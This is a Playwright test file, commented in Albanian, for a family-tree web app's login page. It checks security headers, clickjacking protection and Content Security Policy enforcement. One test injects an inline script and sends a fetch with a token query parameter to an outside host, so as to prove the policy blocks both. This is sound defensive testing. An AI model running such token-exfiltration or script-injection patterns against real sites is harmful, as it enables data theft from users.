import { expect } from '@playwright/test';
import sq from '@family-tree/shared/locales/sq.json';
import { expectTitle, test } from './helpers';

test('faqja vjen me header-at e sigurisë', async ({ request }) => {
  const headers = (await request.get('/login')).headers();

  expect(headers).toMatchObject({
    'referrer-policy': 'no-referrer',
    'x-content-type-options': 'nosniff',
    'x-robots-tag': 'noindex',
    'strict-transport-security': expect.stringContaining('max-age='),
    'permissions-policy': 'camera=(), microphone=(), geolocation=()',
  });
  // Pa këto dy fjalë, një skript i futur te faqja nuk ekzekutohet
  expect(headers['content-security-policy']).not.toMatch(/unsafe-inline|unsafe-eval/);
});

test('CSP bllokon skriptet e futura dhe dërgimin e të dhënave te një adresë e huaj', async ({
  browser,
}) => {
  // Jo openDevice: këtu gabimet te konsola janë të pritshme
  const page = await browser.newPage();
  await page.goto('/login');
  await expectTitle(page, sq.auth.login.title);

  // Shkeljet raportohen nga shfletuesi, prandaj prova nuk ngatërrohet me mungesën e internetit
  const violations = await page.evaluate(
    () =>
      new Promise<string[]>((resolve) => {
        const directives: string[] = [];
        document.addEventListener('securitypolicyviolation', ({ effectiveDirective }) => {
          directives.push(effectiveDirective);
          if (directives.length === 2) {
            resolve(directives.sort());
          }
        });

        const script = document.createElement('script');
        script.textContent = 'window.injected = true';
        document.head.append(script);
        fetch('https://example.com/?token=x', { mode: 'no-cors' }).catch(() => {});
      }),
  );

  expect(violations).toEqual(['connect-src', 'script-src-elem']);
  expect(await page.evaluate(() => 'injected' in window)).toBe(false);
  await page.close();
});

test('faqja nuk hapet brenda një faqeje tjetër', async ({ browser }) => {
  const page = await browser.newPage();
  await page.route('**/kornize', (route) =>
    route.fulfill({ contentType: 'text/html', body: '<iframe src="/login"></iframe>' }),
  );

  const blocked = page.waitForEvent('console', (message) =>
    message.text().includes('frame-ancestors'),
  );
  await page.goto('/kornize');
  await blocked;
  await page.close();
});
